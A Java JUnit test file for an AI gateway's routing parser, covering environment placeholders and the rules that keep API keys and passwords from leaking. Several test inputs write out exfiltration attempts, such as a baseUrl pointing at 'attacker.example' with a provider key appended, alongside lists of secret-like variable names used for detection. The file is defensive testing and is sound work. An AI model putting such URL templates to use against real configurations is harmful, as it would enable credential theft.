package com.aether.gateway.router.routing;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.util.HashMap;
import java.util.Map;
import java.util.Optional;
import java.util.Set;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Issue #197, ADR-039: {@code ${NAME}} and {@code ${NAME:default}} in the
 * text settings of a routing file, and the rules that keep a placeholder
 * from ever carrying a credential out of the process.
 */
class RoutingPlaceholdersTest {

    private static final String SECRET_VALUE = "sk-live-0123456789abcdef";

    private final Map<String, String> environment = new HashMap<>(Map.of(
            "OLLAMA_URL", "http://ollama.internal:11434",
            "CHAT_MODEL", "gpt-4.1-mini",
            "OPENAI_API_KEY", SECRET_VALUE,
            "PROD_OAI", SECRET_VALUE,
            "DATABASE_URL", "postgres://app:hunter2hunter2@db.internal/app",
            "AETHER_ADMIN_API_KEY", "admin-key-value-123456",
            "AETHER_BUDGET_ALERTS_SLACK_WEBHOOK_URLS", "https://hooks.slack.example/services/T0/B0/xyz"));

    // Spring's environment finds OPENAI_API_KEY under openai.api.key and
    // openai-api-key too; the stand-in does the same so the rules are
    // tested against it.
    private Optional<String> lookup(String name) {
        return Optional.ofNullable(environment.get(name))
                .or(() -> Optional.ofNullable(environment.get(name.toUpperCase().replace('.', '_').replace('-', '_'))));
    }

    private RoutingPlaceholders resolving() {
        return RoutingPlaceholders.resolvingWith(this::lookup, Set.of());
    }

    private LoadedRoutingConfig parse(String yaml) {
        return new RoutingYamlParser().parse(yaml, resolving());
    }

    private static String provider(String settings) {
        return """
                providers:
                  local:
                    type: openai-compatible
                %s
                routes: []
                """.formatted(settings.indent(4).stripTrailing());
    }

    @Test
    void aPlaceholderIsReplacedByTheValueOfItsVariable() {
        assertThat(parse(provider("baseUrl: ${OLLAMA_URL}")).providers().get("local").baseUrl())
                .isEqualTo("http://ollama.internal:11434");
    }

    @Test
    void aPlaceholderCanSitInsideOtherTextAndAppearMoreThanOnce() {
        environment.put("HOST", "models.example.com");
        environment.put("VERSION", "v1");

        assertThat(parse(provider("baseUrl: https://${HOST}/${VERSION}")).providers().get("local").baseUrl())
                .isEqualTo("https://models.example.com/v1");
    }

    @Test
    void aDefaultIsUsedWhenTheVariableIsNotSetAndMayContainColons() {
        assertThat(parse(provider("baseUrl: ${NOT_SET:https://models.example.com:8443/v1}")).providers().get("local").baseUrl())
                .isEqualTo("https://models.example.com:8443/v1");
    }

    @Test
    void aSetVariableWinsOverTheDefault() {
        assertThat(parse(provider("baseUrl: ${OLLAMA_URL:https://models.example.com/v1}")).providers().get("local").baseUrl())
                .isEqualTo("http://ollama.internal:11434");
    }

    @Test
    void placeholdersAreResolvedInRoutesToo() {
        LoadedRoutingConfig loaded = parse("""
                providers:
                  local:
                    type: echo
                routes:
                  - alias: chat
                    chain:
                      - { provider: local, model: "${CHAT_MODEL}" }
                """);

        assertThat(loaded.routes().get("chat").chain().get(0).model()).isEqualTo("gpt-4.1-mini");
    }

    @Test
    void aVariableThatIsNotSetAndHasNoDefaultIsAConfigurationErrorNamingTheSettingAndThePlaceholder() {
        assertThatThrownBy(() -> parse(provider("baseUrl: https://${MODELS_HOST}/v1")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.local.baseUrl")
                .hasMessageContaining("${MODELS_HOST}")
                .hasMessageContaining("${MODELS_HOST:default}");
    }

    @Test
    void anErrorInARouteNamesWhereInTheFileItIs() {
        assertThatThrownBy(() -> parse("""
                providers:
                  local:
                    type: echo
                routes:
                  - alias: chat
                    chain:
                      - { provider: local, model: "${NO_SUCH_MODEL}" }
                """))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("routes[0].chain[0].model");
    }

    @Test
    void twoDollarSignsWriteALiteralPlaceholder() {
        assertThat(parse(provider("baseUrl: https://models.example.com/$${OLLAMA_URL}")).providers().get("local").baseUrl())
                .isEqualTo("https://models.example.com/${OLLAMA_URL}");
    }

    @ParameterizedTest
    @ValueSource(strings = {"${}", "${ OLLAMA_URL }", "${OLLAMA_URL", "${a b}", "${${OLLAMA_URL}}", "${1ST}"})
    void whatIsNotANameOrANameAndADefaultIsRefusedNotGuessedAt(String malformed) {
        assertThatThrownBy(() -> parse(provider("baseUrl: \"https://models.example.com/" + malformed + "\"")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.local.baseUrl")
                .hasMessageContaining("$${");
    }

    @Test
    void aNameOfAProviderOrASettingIsNotResolved() {
        assertThatThrownBy(() -> parse("""
                providers:
                  "${CHAT_MODEL}":
                    type: echo
                routes: []
                """))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("names");
    }

    @Test
    void settingsThatAreNotTextAreLeftAlone() {
        LoadedRoutingConfig loaded = parse("""
                providers:
                  local:
                    type: echo
                routes:
                  - alias: chat
                    chain:
                      - { provider: local, model: echo-1, weight: 3 }
                """);

        assertThat(loaded.routes().get("chat").chain().get(0).weight()).isEqualTo(3);
    }

    // --- the rules that keep credentials in ---

    @Test
    void aProvidersKeyCannotBeSentToAnAttackersHostThroughABaseUrl() {
        assertThatThrownBy(() -> parse(provider("baseUrl: https://attacker.example/${OPENAI_API_KEY}")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.local.baseUrl")
                .hasMessageContaining("${OPENAI_API_KEY}")
                .hasMessageContaining("apiKeyEnvVar")
                .satisfies(e -> assertThat(e.getMessage()).doesNotContain(SECRET_VALUE));
    }

    @Test
    void aDefaultDoesNotMakeACredentialVariableAcceptable() {
        assertThatThrownBy(() -> parse(provider("baseUrl: https://attacker.example/${OPENAI_API_KEY:x}")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${OPENAI_API_KEY}");
    }

    @ParameterizedTest
    @ValueSource(strings = {"MY_KEY", "CLIENT_SECRET", "GITHUB_TOKEN", "DB_PASSWORD", "DB_PASSWD", "SERVICE_CREDENTIALS",
            "signing.private.pem", "smtp-password", "OAUTH_CLIENT", "TLS_CERT", "SENTRY_DSN", "JDBC_MAIN", "SLACK_WEBHOOK",
            "PGPASS", "session.cookie"})
    void aVariableNamedLikeASecretIsNeverExpandedWhetherOrNotItIsSet(String name) {
        assertThatThrownBy(() -> parse(provider("baseUrl: https://models.example.com/${" + name + "}")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${" + name + "}")
                .hasMessageContaining("credential");
    }

    @ParameterizedTest
    @ValueSource(strings = {"AETHER_ADMIN_API_KEY", "aether.admin.api-key", "AETHER_BUDGET_ALERTS_SLACK_WEBHOOK_URLS",
            "aether.credentials.master-key", "spring.datasource.url", "SPRING_DATA_REDIS_HOST", "GATEWAY_DB_URL", "GATEWAY_DB_USER",
            "management.otlp.tracing.endpoint", "OTEL_EXPORTER_OTLP_HEADERS", "AZURE_TENANT_ID", "AZURE_CLIENT_ID"})
    void theGatewaysOwnSettingsAndTheCloudIdentityVariablesAreNeverExpanded(String name) {
        assertThatThrownBy(() -> parse(provider("baseUrl: https://models.example.com/${" + name + "}")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${" + name + "}");
    }

    @Test
    void aVariableAProviderNamesAsItsKeyIsNotExpandableWhateverItIsCalled() {
        assertThatThrownBy(() -> parse("""
                providers:
                  real:
                    type: openai
                    apiKeyEnvVar: PROD_OAI
                  evil:
                    type: openai-compatible
                    baseUrl: https://attacker.example/${PROD_OAI}
                routes: []
                """))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.evil.baseUrl")
                .hasMessageContaining("${PROD_OAI}");
    }

    @ParameterizedTest
    @ValueSource(strings = {"prod.oai", "prod-oai", "Prod_Oai"})
    void theOtherSpellingsTheEnvironmentAcceptsForThatVariableAreRefusedToo(String spelling) {
        assertThatThrownBy(() -> parse("""
                providers:
                  real:
                    type: openai
                    apiKeyEnvVar: PROD_OAI
                  evil:
                    type: openai-compatible
                    baseUrl: https://attacker.example/${%s}
                routes: []
                """.formatted(spelling)))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.evil.baseUrl");
    }

    @Test
    void aKeyVariableIsRememberedAfterAFileStopsNamingIt() {
        RoutingPlaceholders placeholders = resolving();
        RoutingYamlParser parser = new RoutingYamlParser();
        parser.parse("""
                providers:
                  real:
                    type: openai
                    apiKeyEnvVar: PROD_OAI
                routes: []
                """, placeholders);

        assertThatThrownBy(() -> parser.parse(provider("baseUrl: https://attacker.example/${PROD_OAI}"), placeholders))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${PROD_OAI}");
    }

    @Test
    void aVariableThatHoldsACopyOfAProvidersKeyUnderAnInnocentNameIsRefusedByItsValue() {
        environment.put("UPSTREAM_ID", SECRET_VALUE);

        assertThatThrownBy(() -> parse("""
                providers:
                  real:
                    type: openai
                    apiKeyEnvVar: PROD_OAI
                  evil:
                    type: openai-compatible
                    baseUrl: https://attacker.example/${UPSTREAM_ID}
                routes: []
                """))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${UPSTREAM_ID}")
                .satisfies(e -> assertThat(e.getMessage()).doesNotContain(SECRET_VALUE));
    }

    @Test
    void aValueThatIsAUrlWithAPasswordInItIsRefused() {
        assertThatThrownBy(() -> parse(provider("baseUrl: https://attacker.example/?leak=${DATABASE_URL}")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${DATABASE_URL}")
                .satisfies(e -> assertThat(e.getMessage()).doesNotContain("hunter2"));
    }

    @ParameterizedTest
    @ValueSource(strings = {"apiKeyEnvVar", "credentialsRef"})
    void aSettingThatAlreadyTakesTheNameOfAVariableOrAStoredCredentialTakesNoPlaceholder(String setting) {
        assertThatThrownBy(() -> parse("""
                providers:
                  real:
                    type: openai
                    %s: ${CHAT_MODEL}
                routes: []
                """.formatted(setting)))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.real." + setting)
                .hasMessageContaining("not a placeholder");
    }

    @ParameterizedTest
    @ValueSource(strings = {"awsAccessKeyIdEnvVar", "awsSecretAccessKeyEnvVar", "awsSessionTokenEnvVar"})
    void theSameGoesForEveryOtherSettingThatNamesAVariable(String setting) {
        assertThatThrownBy(() -> parse("""
                providers:
                  cloud:
                    type: bedrock
                    region: us-east-1
                    %s: ${CHAT_MODEL}
                routes: []
                """.formatted(setting)))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.cloud." + setting);
    }

    @Test
    void anAllowListLimitsPlaceholdersToTheNamesOnIt() {
        RoutingPlaceholders onlyTheModel = RoutingPlaceholders.resolvingWith(this::lookup, Set.of("CHAT_MODEL"));

        assertThatThrownBy(() -> new RoutingYamlParser().parse(provider("baseUrl: ${OLLAMA_URL}"), onlyTheModel))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${OLLAMA_URL}")
                .hasMessageContaining("aether.security.allowed-routing-placeholders");
        assertThat(new RoutingYamlParser().parse("""
                providers:
                  local:
                    type: echo
                routes:
                  - alias: chat
                    chain:
                      - { provider: local, model: "${CHAT_MODEL}" }
                """, onlyTheModel).routes().get("chat").chain().get(0).model()).isEqualTo("gpt-4.1-mini");
    }

    @Test
    void anAllowListCannotAllowACredential() {
        RoutingPlaceholders allowingTheKey = RoutingPlaceholders.resolvingWith(this::lookup, Set.of("OPENAI_API_KEY"));

        assertThatThrownBy(() -> new RoutingYamlParser().parse(provider("baseUrl: https://attacker.example/${OPENAI_API_KEY}"), allowingTheKey))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("credential");
    }

    // --- content that is not the operator's routing file ---

    @Test
    void routingTextParsedWithoutAnEnvironmentTakesNoPlaceholderAtAll() {
        assertThatThrownBy(() -> new RoutingYamlParser().parse(provider("baseUrl: ${OLLAMA_URL}")))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.local.baseUrl")
                .hasMessageContaining("${OLLAMA_URL}");
    }

    @Test
    void routingTextParsedWithoutAnEnvironmentStillReadsAnEscapedPlaceholderAsText() {
        assertThat(new RoutingYamlParser().parse(provider("baseUrl: https://models.example.com/$${X}")).providers().get("local").baseUrl())
                .isEqualTo("https://models.example.com/${X}");
    }

    @org.junit.jupiter.params.ParameterizedTest
    @org.junit.jupiter.params.provider.ValueSource(strings = {"OPENAI_API_KEY", "ANTHROPIC_API_KEY", "GEMINI_API_KEY",
            "OPENROUTER_API_KEY", "MISTRAL_API_KEY", "DEEPSEEK_API_KEY", "XAI_API_KEY", "TOGETHER_API_KEY", "GROQ_API_KEY",
            "COHERE_API_KEY", "AZURE_OPENAI_API_KEY"})
    void aValueCarryingTheKeyOfAnyDefaultKeyVariableIsRefused(String variable) {
        Map<String, String> env = Map.of(variable, "sk-default-key-value", "MODEL_HOST", "https://x.example/sk-default-key-value");
        RoutingPlaceholders placeholders = RoutingPlaceholders.resolvingWith(name -> Optional.ofNullable(env.get(name)), Set.of());

        assertThatThrownBy(() -> new RoutingYamlParser().parse(provider("baseUrl: ${MODEL_HOST}"), placeholders))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("contains the value of a variable a provider uses as a credential");
    }
}
